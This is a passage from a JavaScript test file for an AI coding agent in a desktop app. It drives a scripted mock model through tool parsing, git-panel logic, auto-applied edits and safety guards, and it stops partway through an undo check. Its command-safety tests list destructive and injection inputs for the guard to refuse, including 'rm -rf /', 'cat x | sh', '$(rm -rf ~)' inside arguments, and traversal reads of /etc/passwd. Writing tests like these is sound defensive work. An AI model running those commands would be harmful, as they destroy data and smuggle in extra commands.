/* eslint-disable */
/**
 * ATOMIC Studio — Phase 10 agent headless test.
 *
 * Runs UNDER Electron (like test-full-loop.cjs) against the real built main
 * modules, with the deterministic MOCK provider (STUDIO_MOCK_AI=1) so no API
 * key or credits are ever needed. Exercises the full loop:
 *
 *   tool protocol parse → list/read/search/run tools → staged writes (never
 *   disk) → plan-mode write refusal → unsafe-command refusal → apply (snapshot)
 *   → undo → reject → cancel guard → path-traversal guard.
 *
 *   cd apps/desktop && npm run build && STUDIO_MOCK_AI=1 npx electron scripts/test-agent.cjs
 */
process.env.STUDIO_MOCK_AI = '1'
process.env.STUDIO_MOCK_MEDIA = '1'

const { app } = require('electron')
const path = require('node:path')
const fs = require('node:fs')
const sleep = (ms) => new Promise((r) => setTimeout(r, ms))
const os = require('node:os')

app.setPath('userData', fs.mkdtempSync(path.join(os.tmpdir(), 'studio-agent-test-')))

const OUT = path.resolve(__dirname, '../out/main')
// The built main process is a single CJS bundle; require it via a jail that
// prevents app.whenReady side effects? No — the agent lives in chunks. We
// instead re-require the source modules through electron-vite's build output.
// out/main/index.js bundles everything; agent functions are not exported.
// So: build a tiny secondary entry? Simpler: transpile the TS sources with
// esbuild on the fly, like test-full-loop.cjs does.
const { execSync } = require('node:child_process')

const REPO = path.resolve(__dirname, '../../..')
const SRC = path.resolve(__dirname, '../src')
// STUDIO_AGENT_TEST_DIR lets two runs happen at once (each wipes its own work folder, never the other's).
const WORKDIR = path.resolve(__dirname, process.env.STUDIO_AGENT_TEST_DIR || '../.agent-test')
const esbuild = path.join(REPO, 'node_modules', '.bin', 'esbuild')

fs.rmSync(WORKDIR, { recursive: true, force: true })
fs.mkdirSync(WORKDIR, { recursive: true })

// Transpile the main-process modules the agent needs (CJS, node platform).
execSync(
  `"${esbuild}" ` +
    ['agent', 'providers', 'fs-service', 'diff', 'terminal', 'undo', 'keyvault', 'util', 'index-service', 'static-server', 'git', 'git-exec', 'git-core', 'git-history', 'git-snapshot', 'git-insight', 'forge', 'forge-github', 'forge-atomic', 'forge-gitlab', 'identity', 'remote', 'git-provision', 'audit', 'ai-edit', 'workspaces', 'docker', 'projects', 'starter-page', 'tabs', 'policy', 'insight', 'ledger', 'security', 'compliance', 'decisions', 'analytics', 'drift', 'design', 'models', 'apply-tokens', 'impact', 'dependency', 'testgen', 'runbook', 'publish', 'watcher', 'mcp', 'extensions', 'previewctl', 'memory', 'memory-file', 'process-manager', 'mode', 'menu', 'language', 'media', 'pty', 'buildmetrics']
      .map((m) => `"${path.join(SRC, 'main', m + '.ts')}"`)
      .join(' ') +
    ` --outdir="${path.join(WORKDIR, 'main')}" --format=cjs --platform=node --log-level=silent`,
  { cwd: REPO }
)
// shared/types is types-only — esbuild emits an empty module. shared/replay is a
// pure fold used by a headless unit test, so transpile it too.
execSync(
  `"${esbuild}" "${path.join(SRC, 'shared', 'types.ts')}" "${path.join(SRC, 'shared', 'replay.ts')}" "${path.join(SRC, 'shared', 'design-tokens.ts')}" "${path.join(SRC, 'shared', 'actionplan.ts')}" "${path.join(SRC, 'shared', 'runbook.ts')}" "${path.join(SRC, 'shared', 'publish.ts')}" "${path.join(SRC, 'shared', 'passport.ts')}" "${path.join(SRC, 'shared', 'worksafety.ts')}" "${path.join(SRC, 'shared', 'orphans.ts')}" "${path.join(SRC, 'shared', 'fragile.ts')}" "${path.join(SRC, 'shared', 'tangles.ts')}" "${path.join(SRC, 'shared', 'deletesafety.ts')}" "${path.join(SRC, 'shared', 'scriptrisk.ts')}" "${path.join(SRC, 'shared', 'coverage.ts')}" "${path.join(SRC, 'shared', 'sizefmt.ts')}" "${path.join(SRC, 'shared', 'ansi.ts')}" "${path.join(SRC, 'shared', 'ipc.ts')}" "${path.join(SRC, 'shared', 'mode.ts')}" "${path.join(SRC, 'shared', 'roles.ts')}" "${path.join(SRC, 'shared', 'media.ts')}" "${path.join(SRC, 'shared', 'conflicts.ts')}" "${path.join(SRC, 'shared', 'file-icons.ts')}" "${path.join(SRC, 'shared', 'git-porcelain.ts')}" "${path.join(SRC, 'shared', 'unidiff.ts')}" "${path.join(SRC, 'shared', 'gitnames.ts')}" "${path.join(SRC, 'shared', 'gitref.ts')}" "${path.join(SRC, 'shared', 'gitlog.ts')}" "${path.join(SRC, 'shared', 'say.ts')}" --outdir="${path.join(WORKDIR, 'shared')}" --format=cjs --platform=node --log-level=silent`,
  { cwd: REPO }
)

{
  const I = path.join(SRC, 'renderer', 'src', 'i18n')
  const parts = fs.readdirSync(path.join(I, 'locales', 'parts')).map((f) => path.join(I, 'locales', 'parts', f))
  const files = [path.join(I, 'core.ts'), path.join(I, 'locales', 'en.ts'), path.join(I, 'locales', 'ar.ts'), ...parts]
  const list = files.map((f) => `"${f}"`).join(' ')
  // shared/say.ts reaches the wording at ../renderer/src/i18n/core
  execSync(`"${esbuild}" ${list} --outbase="${SRC}" --outdir="${WORKDIR}" --format=cjs --platform=node --log-level=silent`, { cwd: REPO })
  // the language dictionaries the rtl checks load
  execSync(`"${esbuild}" ${list} --outbase="${path.join(SRC, 'renderer', 'src')}" --outdir="${path.join(WORKDIR, 'rtl')}" --format=cjs --platform=node --log-level=silent`, { cwd: REPO })
}

// The Insight cards keep their wording in the dictionary, so wording checks read it there.
const reviewWording = () => fs.readFileSync(path.join(SRC, 'renderer', 'src', 'i18n', 'locales', 'parts', 'review.en.ts'), 'utf8')

// The Git panel's pure fold. It lives in the renderer but touches no DOM and no window.studio —
// its own header says it is "testable without an Electron window", which was aspirational until
// this line: nothing exercised it. The staged/unstaged split is the part most likely to be subtly
// wrong, and it is the part a screenshot cannot check.
execSync(
  `"${esbuild}" "${path.join(SRC, 'renderer', 'src', 'components', 'git-panel', 'derive.ts')}" "${path.join(SRC, 'renderer', 'src', 'components', 'git-panel', 'coordinator.ts')}" ` +
    `--outdir="${path.join(WORKDIR, 'gitpanel')}" --format=cjs --platform=node --log-level=silent`,
  { cwd: REPO }
)

// The Explorer's tree model — pure, and transpiled on its own because esbuild rebuilds the shared
// directory structure when one command spans two source folders (the git-panel outputs would move
// down a level and every require here would miss).
execSync(
  `"${esbuild}" "${path.join(SRC, 'renderer', 'src', 'components', 'explorer', 'model.ts')}" ` +
    `--outdir="${path.join(WORKDIR, 'explorer')}" --format=cjs --platform=node --log-level=silent`,
  { cwd: REPO }
)

// Arabic polish track: the shortcut-label helper and the two language dictionaries. All three are
// pure (no React, no DOM), and share one source root so the output keeps `i18n/locales/` beside
// `keys.js`.
execSync(
  `"${esbuild}" "${path.join(SRC, 'renderer', 'src', 'keys.ts')}" "${path.join(SRC, 'renderer', 'src', 'i18n', 'locales', 'en.ts')}" "${path.join(SRC, 'renderer', 'src', 'i18n', 'locales', 'ar.ts')}" ` +
    `--outbase="${path.join(SRC, 'renderer', 'src')}" --outdir="${path.join(WORKDIR, 'rtl')}" --format=cjs --platform=node --log-level=silent`,
  { cwd: REPO }
)

// Arabic Builder surface track. Two bundles, both self-contained so nothing has to be resolved from
// the work folder:
//  arabic/    — the pure wording engine (i18n/core.ts) and the agent dock's view-model fold
//               (agent-panel/derive.ts, which pulls in shared/actionplan).
//  arabic-ui/ — the agent dock itself plus React's string renderer and the language switch, in ONE
//               file so the components and the test share a single copy of the language state.
execSync(
  `"${esbuild}" "${path.join(SRC, 'renderer', 'src', 'i18n', 'core.ts')}" "${path.join(SRC, 'renderer', 'src', 'components', 'agent-panel', 'derive.ts')}" ` +
    `--bundle --outbase="${path.join(SRC, 'renderer', 'src')}" --outdir="${path.join(WORKDIR, 'arabic')}" --format=cjs --platform=node --log-level=silent`,
  { cwd: REPO }
)
{
  const R = path.join(SRC, 'renderer', 'src')
  const q = (p) => JSON.stringify(p)
  fs.mkdirSync(path.join(WORKDIR, 'arabic-ui'), { recursive: true })
  fs.writeFileSync(
    path.join(WORKDIR, 'arabic-ui', 'entry.src.ts'),
    `export { default as React } from ${q(require.resolve('react'))}\n` +
      `export { renderToStaticMarkup } from ${q(require.resolve('react-dom/server'))}\n` +
      `export { setLocale, translator } from ${q(path.join(R, 'i18n', 'index.ts'))}\n` +
      `export { AgentPanel } from ${q(path.join(R, 'components', 'AgentPanel.tsx'))}\n` +
      `export { AgentInput, AgentHeader, DiffPreview, MissionHero, ExecutionTimeline, deriveDiffFiles, deriveAppliedFiles } from ${q(path.join(R, 'components', 'agent-panel', 'index.ts'))}\n` +
      `export { BuildReceiptCard } from ${q(path.join(R, 'components', 'agent-panel', 'build-receipt.tsx'))}\n`
  )
  execSync(
    `"${esbuild}" "${path.join(WORKDIR, 'arabic-ui', 'entry.src.ts')}" --bundle --outfile="${path.join(WORKDIR, 'arabic-ui', 'entry.js')}" --format=cjs --platform=node --log-level=silent`,
    { cwd: REPO }
  )
}

// ---------------------------------------------------------------- fixture project
const PROJ = path.join(WORKDIR, 'proj')
let cleanupCounter = 0
/** Remove OUR uniquely-named test file from the real Trash, so running the suite leaves no residue.
 *  Name-matched exactly against a pid-stamped name, so it can never touch a user's own file. */
function purgeFromTrash(uniqueName) {
  if (process.platform !== 'darwin') return // only macOS exposes the bin as a plain folder
  try {
    const t = path.join(require('node:os').homedir(), '.Trash', uniqueName)
    if (fs.existsSync(t) && /^atomic-trash-test-\d+-\d+\.(txt|png)$/.test(uniqueName)) fs.rmSync(t, { force: true })
  } catch { /* best effort — never fail a test over cleanup */ }
}
fs.mkdirSync(path.join(PROJ, 'src'), { recursive: true })
fs.writeFileSync(path.join(PROJ, 'package.json'), JSON.stringify({ name: 'fixture', version: '1.0.0' }, null, 2))
fs.writeFileSync(path.join(PROJ, 'src/app.js'), `function greet() {\n  return 'hello'\n}\nmodule.exports = { greet }\n`)
fs.writeFileSync(path.join(PROJ, 'src/util.js'), `const MAGIC_TOKEN_XYZ = 42\nmodule.exports = { MAGIC_TOKEN_XYZ }\n`)

// ---------------------------------------------------------------- scripted model
// Reply sequence for the BUILD run: the "model" explores, hits every guard, edits.
const buildScript = [
  // 1. list
  'Let me see the project.\nACTION list_files',
  // 2. search
  'Looking for the magic token.\nACTION search MAGIC_TOKEN_XYZ',
  // 3. read
  'I will read the app file.\nACTION read_file src/app.js',
  // 4. path traversal attempt (must be refused, loop continues)
  'ACTION read_file ../../../etc/hosts',
  // 5. unsafe command (must be refused + surfaced)
  'ACTION run rm -rf /',
  // 6. safe command
  'ACTION run node src/app.js',
  // 7. write without fence (protocol error path)
  'ACTION write src/app.js\nno fence here',
  // 8. proper write
  "Updating the greeting.\nACTION write src/app.js\n```js\nfunction greet() {\n  return 'hello ATOMIC'\n}\nmodule.exports = { greet }\n```",
  // 9. second file (new file)
  'Adding a constants file.\nACTION write src/constants.js\n```js\nmodule.exports = { BRAND: "ATOMIC" }\n```',
  // 10. done
  'ACTION done\nUpdated the greeting and added a constants file.'
]

const planScript = [
  'ACTION read_file src/app.js',
  'ACTION write src/app.js\n```js\nhacked\n```', // must be refused in plan mode
  'ACTION done\nProposed: change the greeting text.'
]

const SCRIPT_FILE = path.join(WORKDIR, 'script.json')

/** Write a fresh reply script AND reset the mock's cursor so it starts at reply 0. */
function writeScript(replies) {
  fs.writeFileSync(SCRIPT_FILE, JSON.stringify(replies))
  fs.rmSync(SCRIPT_FILE + '.idx', { force: true })
}

// ---------------------------------------------------------------- harness
const results = []
let failed = 0
function record(name, ok, detail) {
  results.push({ name, ok, detail })
  if (!ok) failed++
  console.log(`  ${ok ? '\x1b[32mPASS\x1b[0m' : '\x1b[31mFAIL\x1b[0m'}  ${name}${detail ? `\n          ↳ ${detail}` : ''}`)
}
async function step(name, fn) {
  try {
    const detail = await fn()
    record(name, true, detail || '')
  } catch (err) {
    record(name, false, err && err.message ? err.message : String(err))
  }
}

app.whenReady().then(async () => {
  console.log('\n\x1b[1mATOMIC Studio — Phase 10 agent headless test\x1b[0m\n')

  const agent = require(path.join(WORKDIR, 'main', 'agent.js'))
  const undo = require(path.join(WORKDIR, 'main', 'undo.js'))
  const terminal = require(path.join(WORKDIR, 'main', 'terminal.js'))
  const gitView = require(path.join(WORKDIR, 'gitpanel', 'derive.js'))

  const events = []
  const emit = (ev) => events.push(ev)
  const byType = (t) => events.filter((e) => e.type === t)

  // ---------- provider registry ----------
  await step('provider registry includes Kimi (Moonshot, OpenAI-compatible)', () => {
    const providers = require(path.join(WORKDIR, 'main', 'providers.js'))
    const kimi = providers.PROVIDERS.find((p) => p.id === 'kimi')
    if (!kimi) throw new Error('kimi missing from PROVIDERS')
    if (kimi.kind !== 'openai') throw new Error(`kind = ${kimi.kind}`)
    if (kimi.baseURL !== 'https://api.moonshot.ai/v1') throw new Error(`baseURL = ${kimi.baseURL}`)
    if (!kimi.needsKey) throw new Error('kimi must require an API key')
    if (!kimi.defaultModel) throw new Error('no default model')
    // Real incident: `kimi-latest` was Moonshot's own auto-tracking alias for their newest flagship —
    // they discontinued it 2026-01-28 and it started 404ing outright, which read as a broken/unpaid key
    // for six months before anyone noticed. This pins the CURRENT model so a revert to the dead alias
    // (or another provider-side rename) fails loudly here instead of silently in a paid user's agent run.
    if (kimi.defaultModel === 'kimi-latest') throw new Error('kimi-latest was discontinued by Moonshot on 2026-01-28 — it 404s. Use their current flagship instead.')
    if (kimi.defaultModel !== 'kimi-k3') throw new Error(`expected the current flagship 'kimi-k3', got '${kimi.defaultModel}' — if Moonshot renamed it again, update this pin, don't just delete the check`)
    return `${kimi.label} · ${kimi.baseURL} · default ${kimi.defaultModel}`
  })

  // ---------- protocol parser unit checks ----------
  await step('git view: the staged/unstaged split, including a file that is in BOTH', () => {
    const { splitChanges } = gitView
    const r = splitChanges([
      { file: 'a.ts', x: 'M', y: ' ' },   // staged only
      { file: 'b.ts', x: ' ', y: 'M' },   // working tree only
      { file: 'c.ts', x: 'M', y: 'M' },   // staged an edit, then edited again — BOTH lists
      { file: 'd.ts', x: '?', y: '?' },   // untracked
      { file: 'e.ts', x: 'U', y: 'U' },   // conflicted
      { file: 'f.ts', x: 'A', y: 'A' }    // also unmerged (both added)
    ])
    const names = (rows) => rows.map((x) => x.file).sort().join(',')
    if (names(r.staged) !== 'a.ts,c.ts') throw new Error(`staged: ${names(r.staged)}`)
    // c.ts MUST appear twice. Deduplicating it is how someone commits believing an edit was
    // included that was not — the file header calls this out and it is worth an assertion.
    if (names(r.unstaged) !== 'b.ts,c.ts,d.ts') throw new Error(`unstaged: ${names(r.unstaged)}`)
    if (r.conflicts.sort().join(',') !== 'e.ts,f.ts') throw new Error(`conflicts: ${r.conflicts}`)
    if (r.unstaged.find((x) => x.file === 'd.ts').kind !== 'new') throw new Error('untracked must read as new')
    return 'both-lists case preserved; ?? is new; U/U and A/A are conflicts'
  })

  await step('git view: an in-flight stage moves the row at once, and rolls back cleanly', () => {
    const { applyPendingMoves } = gitView
    const base = {
      isRepo: true, isRepoRoot: true, isIgnored: false, branch: 'main', ahead: 0, behind: 0,
      staged: [{ file: 'a.ts', code: 'M', kind: 'modified' }],
      unstaged: [{ file: 'b.ts', code: 'M', kind: 'modified' }],
      conflicts: [], merging: false, clean: false
    }
    const staging = applyPendingMoves(base, new Map([['b.ts', 'staged']]))
    if (staging.staged.map((r) => r.file).sort().join(',') !== 'a.ts,b.ts') throw new Error('b.ts did not move to staged')
    if (staging.unstaged.length !== 0) throw new Error('b.ts still shown as unstaged')

    const unstaging = applyPendingMoves(base, new Map([['a.ts', 'unstaged']]))
    if (unstaging.unstaged.map((r) => r.file).sort().join(',') !== 'a.ts,b.ts') throw new Error('a.ts did not move to unstaged')

    // Rolling back is just dropping the entry — no second round-trip, and the original view returns.
    const rolled = applyPendingMoves(base, new Map())
    if (rolled !== base) throw new Error('an empty pending map must return the SAME view object')

    // A row git has already caught up with must not be duplicated into its destination.
    const already = applyPendingMoves(base, new Map([['a.ts', 'staged']]))
    if (already.staged.filter((r) => r.file === 'a.ts').length !== 1) throw new Error('duplicated a row')
    return 'moves instantly, no duplicates, and an empty map is identity'
  })

  await step('git view: a row knows its own leaf, folder and icon', () => {
    const { splitRow, fileGlyph } = gitView
    const deep = splitRow('apps/desktop/src/main/index.ts')
    if (deep.name !== 'index.ts' || deep.dir !== 'apps/desktop/src/main') throw new Error(JSON.stringify(deep))
    // A file at the repo root has no directory half to draw — an empty string, not 'undefined'
    // or '.', because the component renders it only when truthy.
    const root = splitRow('README.md')
    if (root.name !== 'README.md' || root.dir !== '') throw new Error(JSON.stringify(root))

    if (fileGlyph('src/App.tsx') !== 'file-code') throw new Error('tsx should be code')
    if (fileGlyph('package.json') !== 'braces') throw new Error('json should be braces')
    // The dotfile case: '.gitignore' has ONE dot, at index 0. Treating that as "no extension"
    // is the off-by-one that would give every dotfile the generic icon.
    if (fileGlyph('.gitignore') !== 'file') throw new Error('.gitignore should fall through to the generic icon')
    if (fileGlyph('.env') !== 'settings') throw new Error('.env should read as configuration')
    if (fileGlyph('a/b/c') !== 'file') throw new Error('an extensionless file should not crash or guess')
    return 'leaf/dir split, and the icon comes from the extension including the dotfile edge'
  })

  await step('git view: where this project pushes, and the no-upstream case that plain push fails on', () => {
    const { deriveRemote, remoteHost } = gitView
    // Every URL shape git accepts must yield a host a person recognises, because this string is
    // what the panel shows INSTEAD of the URL.
    if (remoteHost('ssh://git@203.0.113.10/srv/atomic/git/studio.git') !== '203.0.113.10') throw new Error('ssh:// host')
    if (remoteHost('git@github.com:me/x.git') !== 'github.com') throw new Error('scp-style host')
    if (remoteHost('https://user@gitlab.internal/g/x.git') !== 'gitlab.internal') throw new Error('https host with userinfo')
    if (remoteHost('/Volumes/stick/x.git') !== 'this machine') throw new Error('a local path is still a real remote')
    if (remoteHost('') !== '') throw new Error('no url, no host')

    const none = deriveRemote([], undefined)
    if (none.state !== 'no-remote') throw new Error('an empty remote list is not "connected"')

    // THE case this exists for: a remote is configured but the branch has never been pushed.
    // `git push` with no arguments FAILS here, so it must not read as 'connected'.
    const fresh = deriveRemote([{ name: 'origin', fetchUrl: 'ssh://git@host/x.git', pushUrl: 'ssh://git@host/x.git' }], undefined)
    if (fresh.state !== 'no-upstream') throw new Error('a remote without an upstream must be its own state')
    if (fresh.host !== 'host') throw new Error('host not derived')

    const ok = deriveRemote([{ name: 'origin', fetchUrl: 'ssh://git@host/x.git', pushUrl: '' }], 'origin/main')
    if (ok.state !== 'connected') throw new Error('tracking branch means connected')
    // pushUrl is empty here; a `git remote -v` with only a fetch line must still show a host.
    if (ok.url !== 'ssh://git@host/x.git') throw new Error('fell back to nothing instead of the fetch URL')

    // No 'origin'? Use whatever single remote there is rather than claiming none exists.
    const odd = deriveRemote([{ name: 'upstream', fetchUrl: 'ssh://git@h2/x.git', pushUrl: 'ssh://git@h2/x.git' }], undefined)
    if (odd.name !== 'upstream' || odd.host !== 'h2') throw new Error('a non-origin remote was ignored')
    return 'ssh/scp/https/path hosts; no-remote, no-upstream and connected are three different answers'
  })

  await step('parseAction: plain tool line + preamble', () => {
    const p = agent.parseAction('Reading it.\nACTION read_file src/x.ts')
    if ('error' in p) throw new Error(p.error)
    if (p.tool !== 'read_file' || p.arg !== 'src/x.ts' || p.preamble !== 'Reading it.') throw new Error(JSON.stringify(p))
    return 'ok'
  })
  await step('parseAction: a native tool-calling model cannot create folders named after its own markup', () => {
    // The exact shape OpenCode Zen produced on 2026-09-01. Stripping only <tool_call> left
    // `<arg_key>path</arg_key><arg_value>README.md</arg_value>` as the PATH, and the slashes inside
    // `</arg_key>` made fs-service build a directory tree out of XML fragments.
    const real = [
      '<tool_call>ACTION',
      'write<arg_key>path</arg_key>',
      '<arg_value>README.md</arg_value></tool_call>',
      '```md',
      '# hello',
      '```'
    ].join('\n')
    const p1 = agent.parseAction(real)
    if (p1.error) throw new Error(`refused a recoverable shape: ${p1.error}`)
    if (p1.tool !== 'write') throw new Error(`tool ${p1.tool}`)
    if (p1.arg !== 'README.md') throw new Error(`path came out as ${JSON.stringify(p1.arg)}`)
    if (!p1.body.includes('# hello')) throw new Error('body lost')

    // Belt: unknown markup we have not taught it about must be REFUSED, never written.
    const alien = 'ACTION write <path>src/x.ts</path>\n```ts\nx\n```'
    const p2 = agent.parseAction(alien)
    if (!p2.error) throw new Error(`wrote a path with angle brackets: ${JSON.stringify(p2.arg)}`)
    if (!/plain text/i.test(p2.error)) throw new Error('the refusal must tell the model what to do instead')

    // And the ordinary form still works.
    const p3 = agent.parseAction('ACTION write src/App.tsx\n```tsx\nok\n```')
    if (p3.error || p3.arg !== 'src/App.tsx') throw new Error('plain form broke')
    return 'arg markup unwrapped, split ACTION rejoined, unknown markup refused with guidance'
  })

  await step('parseAction: write requires a fenced body', () => {
    const bad = agent.parseAction('ACTION write a.txt\nno fence')
    if (!('error' in bad)) throw new Error('accepted a write without a fence')
    const good = agent.parseAction('ACTION write a.txt\n```\nBODY\n```')
    if ('error' in good || good.body !== 'BODY') throw new Error(JSON.stringify(good))
    return 'ok'
  })
  await step('parseAction: done captures the summary', () => {
    const p = agent.parseAction('ACTION done\nAll finished.')
    if ('error' in p || p.tool !== 'done' || !p.body.includes('All finished')) throw new Error(JSON.stringify(p))
    return 'ok'
  })
  await step('isAgentSafeCommand: allowlist + no chaining', () => {
    const t = terminal.isAgentSafeCommand
    const good = [
      'ls', 'git status', 'npm run build', 'npm test', 'npx tsc --noEmit', 'node src/app.js',
      // Fix: the agent could diagnose "dependencies are missing" but never install them itself —
      // it could only tell a non-coder to open the Terminal panel and do it by hand.
      'npm install', 'npm i', 'npm i -D lodash', 'npm install react@18',
      'yarn', 'yarn install', 'yarn add react', 'pnpm install', 'pnpm add react',
      'bun install', 'bun add react', 'pip install -r requirements.txt', 'poetry install',
      // Real bug report: the agent wrote its own tasks.js, then tried `node tasks.js add "Buy milk"`
      // to prove it worked, and got refused — a `"quoted argument with a space"` is completely
      // normal CLI usage, not an attack. Same for a plain numeric/word arg.
      'node tasks.js add "Buy milk"', 'node tasks.js remove 1', `node tasks.js add 'Buy milk'`
    ]
    const bad = [
      'rm -rf /', 'curl http://x', 'npm run build && rm -rf /', 'git status; rm x', 'echo hi > f', 'cat x | sh',
      // Installers must stay just as injection-safe as every other pattern here.
      'npm install $(rm -rf ~)', 'npm install `evil`', 'npm install pkg && rm -rf /',
      'npm install pkg; rm -rf /', 'npm install pkg > out.txt', 'yarn add pkg | sh',
      // `node` args are quoted-string-or-bare-word now (not "anything") — command substitution and
      // backticks inside the quotes must still be refused, or a quoted arg becomes an injection hole.
      'node tasks.js add "$(rm -rf ~)"', 'node tasks.js add "`whoami`"', 'node tasks.js; rm -rf /'
    ]
    for (const c of good) if (!t(c)) throw new Error(`should allow: ${c}`)
    for (const c of bad) if (t(c)) throw new Error(`should refuse: ${c}`)
    // Wave 21: the safe list still says yes to `npm run <script>`, but the SCRIPT ITSELF is now read.
    // Against the real project on disk (a package.json with no scripts key) nothing is refused.
    if (terminal.scriptVerdictFor(PROJ, 'ls') !== null) throw new Error('a non-npm-run command has no script verdict')
    const ordinary = terminal.scriptVerdictFor(PROJ, 'npm run build')
    if (!ordinary || ordinary.risk !== 'safe') throw new Error('an undeclared script on a real project must stay allowed: ' + JSON.stringify(ordinary))
    // Now give that project a genuinely dangerous shortcut and prove it is refused BY BODY.
    const pkgPath = path.join(PROJ, 'package.json')
    const original = fs.readFileSync(pkgPath, 'utf8')
    try {
      const pkg = JSON.parse(original)
      pkg.scripts = { ...(pkg.scripts || {}), build: 'vite build', postbuild: 'wrangler pages deploy dist' }
      fs.writeFileSync(pkgPath, JSON.stringify(pkg, null, 2))
      const v = terminal.scriptVerdictFor(PROJ, 'npm run build')
      if (!v || v.risk !== 'risky') throw new Error('a postbuild deploy in the REAL package.json must be refused: ' + JSON.stringify(v))
      if (!/wrangler/.test(v.matched || '')) throw new Error('the refusal must quote the real command: ' + JSON.stringify(v))
    } finally {
      fs.writeFileSync(pkgPath, original) // leave the fixture byte-identical
    }
    if (fs.readFileSync(pkgPath, 'utf8') !== original) throw new Error('fixture package.json was not restored')
    // `node <file>` is ALSO on the safe list — a deploy.js at the project root is completely ordinary,
    // so the wave's promise would be hollow if only npm scripts were inspected.
    fs.writeFileSync(path.join(PROJ, 'deploy.js'), "require('child_process').execSync('wrangler pages deploy dist')\n")
    const nodeV = terminal.scriptVerdictFor(PROJ, 'node deploy.js')
    if (!nodeV || nodeV.risk !== 'risky') throw new Error('`node deploy.js` that deploys must be refused: ' + JSON.stringify(nodeV))
    fs.writeFileSync(path.join(PROJ, 'harmless.js'), "console.log('hello')\n")
    const okV = terminal.scriptVerdictFor(PROJ, 'node harmless.js')
    if (!okV || okV.risk !== 'safe') throw new Error('an ordinary node script must still run: ' + JSON.stringify(okV))
    const outside = terminal.scriptVerdictFor(PROJ, 'node ../../../etc/passwd')
    if (!outside || outside.risk === 'safe') throw new Error('a file OUTSIDE the project cannot be vetted, so it must not be waved through: ' + JSON.stringify(outside))
    // Arguments after the filename must not let a script slip past the check entirely.
    fs.writeFileSync(path.join(PROJ, 'deploy2.js'), "require('child_process').execSync('vercel --prod')\n")
    const withArgs = terminal.scriptVerdictFor(PROJ, 'node deploy2.js --yes')
    if (!withArgs || withArgs.risk !== 'risky') throw new Error('`node deploy2.js --yes` must still be inspected: ' + JSON.stringify(withArgs))
    fs.rmSync(path.join(PROJ, 'deploy2.js'), { force: true })
    // npm's lifecycle aliases run project scripts WITHOUT the word "run" — the documented dangerous case.
    const pkgPath2 = path.join(PROJ, 'package.json')
    const orig2 = fs.readFileSync(pkgPath2, 'utf8')
    try {
      const pkg2 = JSON.parse(orig2)
      pkg2.scripts = { test: 'prisma migrate reset --force' }
      fs.writeFileSync(pkgPath2, JSON.stringify(pkg2, null, 2))
      const t1 = terminal.scriptVerdictFor(PROJ, 'npm test')
      if (!t1 || t1.risk !== 'risky') throw new Error('`npm test` must classify the test script, not skip it: ' + JSON.stringify(t1))
      pkg2.scripts = { postinstall: 'wrangler pages deploy dist' }
      fs.writeFileSync(pkgPath2, JSON.stringify(pkg2, null, 2))
      const t2 = terminal.scriptVerdictFor(PROJ, 'npm ci')
      if (!t2 || t2.risk !== 'risky') throw new Error('`npm ci` runs install hooks — a postinstall deploy must be caught: ' + JSON.stringify(t2))
    } finally {
      fs.writeFileSync(pkgPath2, orig2)
    }
    if (terminal.scriptVerdictFor(PROJ, 'node missing.js') !== null) throw new Error('a missing file is calm (node errors on its own)')
    fs.rmSync(path.join(PROJ, 'deploy.js'), { force: true })
    fs.rmSync(path.join(PROJ, 'harmless.js'), { force: true })
    return `${good.length} allowed, ${bad.length} refused, package.json postbuild + node deploy.js refused`
  })

  // ---------- BUILD-mode run ----------
  writeScript(buildScript)
  process.env.STUDIO_MOCK_SCRIPT = SCRIPT_FILE

  const appJsBefore = fs.readFileSync(path.join(PROJ, 'src/app.js'), 'utf8')

  await step('build run completes with done', async () => {
    const res = await agent.startAgent(
      { projectPath: PROJ, instruction: 'Improve the greeting', mode: 'build', provider: 'mock' },
      emit
    )
    if (!res.ok) throw new Error(res.error)
    const done = byType('done')
    if (done.length !== 1) throw new Error(`done events: ${done.length}; errors: ${JSON.stringify(byType('error'))}`)
    return done[0].summary.slice(0, 60)
  })

  await step('tools ran: list_files, search, read_file, run', () => {
    const tools = byType('tool').map((e) => e.tool)
    for (const t of ['list_files', 'search', 'read_file', 'run']) if (!tools.includes(t)) throw new Error(`missing ${t} in ${tools}`)
    return tools.join(', ')
  })

  await step('path traversal was refused (no crash, loop continued)', () => {
    const bad = byType('tool').find((e) => e.tool === 'read_file' && e.detail.includes('..'))
    if (!bad) throw new Error('traversal attempt not recorded')
    if (bad.ok) throw new Error('traversal read reported ok=true')
    return bad.detail
  })

  await step('unsafe command was blocked and surfaced', () => {
    const blocked = byType('command-blocked')
    if (blocked.length !== 1 || !blocked[0].command.includes('rm -rf')) throw new Error(JSON.stringify(blocked))
    return blocked[0].command
  })

  await step('2 edits auto-applied (1 modified + 1 new) — build mode has no approval step', () => {
    // Real bug this design fixes: the agent used to stage a write, then immediately try to run it,
    // and fail because nothing was on disk yet — build mode now writes to disk the instant it stages,
    // so `staged` is empty again by the time the run resolves, and disk already has both files.
    const applied = byType('applied')
    if (applied.length !== 2) throw new Error(`applied: ${applied.length}`)
    const appEdit = applied.find((e) => e.edit.path === 'src/app.js').edit
    const newEdit = applied.find((e) => e.edit.path === 'src/constants.js').edit
    if (appEdit.isNew) throw new Error('app.js edit wrong')
    if (!newEdit.isNew) throw new Error('constants.js should be isNew')
    if (fs.readFileSync(path.join(PROJ, 'src/app.js'), 'utf8') === appJsBefore) throw new Error('app.js was not written to disk')
    if (!fs.existsSync(path.join(PROJ, 'src/constants.js'))) throw new Error('constants.js was not written to disk')
    if (agent.getAgentState().staged.length !== 0) throw new Error('nothing should remain staged after a normal (non-secret) write')
    return `+${appEdit.added} −${appEdit.removed} on app.js; new file auto-applied`
  })

  await step('diff marks the changed line', () => {
    const appEdit = byType('applied').find((e) => e.edit.path === 'src/app.js').edit
    const adds = appEdit.diff.filter((l) => l.kind === 'add').map((l) => l.text)
    if (!adds.some((t) => t.includes('hello ATOMIC'))) throw new Error(`adds: ${JSON.stringify(adds)}`)
    return adds[0]
  })

  await step('auto-apply is undoable, and a redundant manual apply is a safe no-op', async () => {
    const now = fs.readFileSync(path.join(PROJ, 'src/app.js'), 'utf8')
    if (!now.includes('hello ATOMIC')) throw new Error('app.js not updated')
    if (!undo.canUndo()) throw new Error('not undoable')
    const res = await agent.applyStaged('all') // nothing left staged — must not error or touch anything
    if (!res.ok || res.applied.length !== 0) throw new Error(JSON.stringify(res))
    return 'undoable; re-apply with nothing staged is a no-op'
  })

  await step('undo restores an edited file byte-for-byte and REMOVES a newly-created one', () => {
    undo.undo() // constants.js — did NOT exist before → REMOVED, not left as an empty file
